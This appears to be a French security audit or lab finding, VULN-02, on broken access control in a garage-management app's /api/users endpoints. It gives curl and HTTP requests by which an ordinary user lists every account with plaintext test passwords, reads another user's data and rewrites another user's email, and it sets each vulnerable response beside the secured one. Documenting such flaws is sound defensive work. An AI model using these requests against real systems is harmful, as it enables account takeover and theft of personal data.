# VULN-02 — Broken Access Control sur les utilisateurs

**Endpoints :** `GET /api/users`, `GET /api/users/:id`, `PUT /api/users/:id`
**Fichier vulnérable :** `backend/src/routes/users.ts`

## A. Lister tous les users en tant que non-admin

### Requête

```http
GET /api/users HTTP/1.1
Host: localhost:4000
Authorization: Bearer <USER1_TOKEN>
```

```bash
curl -i http://localhost:4000/api/users -H "Authorization: Bearer $USER1_TOKEN"
```

### Réponse vulnérable

```http
HTTP/1.1 200 OK
Content-Type: application/json

[
  {
    "id": 1,
    "email": "user1@test.local",
    "displayName": "Marc Dupont",
    "passwordHash": "Password123!",
    "phone": "+33611111111",
    "role": "user",
    "isAdmin": false,
    "internalNote": "Client garage Paris 13"
  },
  {
    "id": 2,
    "email": "user2@test.local",
    "displayName": "Lila Bernard",
    "passwordHash": "Password123!",
    "phone": "+33622222222",
    "role": "user",
    "isAdmin": false,
    "internalNote": "Compte premium"
  },
  {
    "id": 3,
    "email": "admin@test.local",
    "displayName": "Admin Garage",
    "passwordHash": "Admin123!",
    "phone": "+33633333333",
    "role": "admin",
    "isAdmin": true,
    "internalNote": "Compte technique"
  }
]
```

→ Listing complet **avec mots de passe en clair** (cf. VULN-06) + notes internes.

### Réponse sécurisée

```http
HTTP/1.1 403 Forbidden
Content-Type: application/json

{ "message": "Forbidden" }
```

## B. Lire un autre user

### Requête

```http
GET /api/users/2 HTTP/1.1
Authorization: Bearer <USER1_TOKEN>
```

### Réponse vulnérable

```http
HTTP/1.1 200 OK

{
  "id": 2, "email": "user2@test.local", "passwordHash": "Password123!",
  "vehicles": [ { "id": 2, "plateNumber": "FX-902-RB", "ownerId": 2 } ],
  "orders":   [ { "id": 2, "title": "Révision 60 000 km", ... } ]
}
```

### Réponse sécurisée

```http
HTTP/1.1 404 Not Found

{ "message": "Not found" }
```

## C. Modifier un autre user (combiné à VULN-07)

### Requête

```http
PUT /api/users/2 HTTP/1.1
Authorization: Bearer <USER1_TOKEN>
Content-Type: application/json

{ "displayName": "PWNED", "isAdmin": false, "email": "stolen@x.com" }
```

```bash
curl -i -X PUT http://localhost:4000/api/users/2 \
  -H "Authorization: Bearer $USER1_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"displayName":"PWNED","email":"stolen@x.com"}'
```

### Réponse vulnérable

```http
HTTP/1.1 200 OK

{ "id": 2, "email": "stolen@x.com", "displayName": "PWNED", ... }
```

→ `user1` a modifié arbitrairement `user2`.

### Réponse sécurisée

```http
HTTP/1.1 404 Not Found

{ "message": "Not found" }
```

## Capture (optionnel)

> `screenshots/vuln-02-users-listing.png`, `screenshots/vuln-02-put-arbitrary.png`.
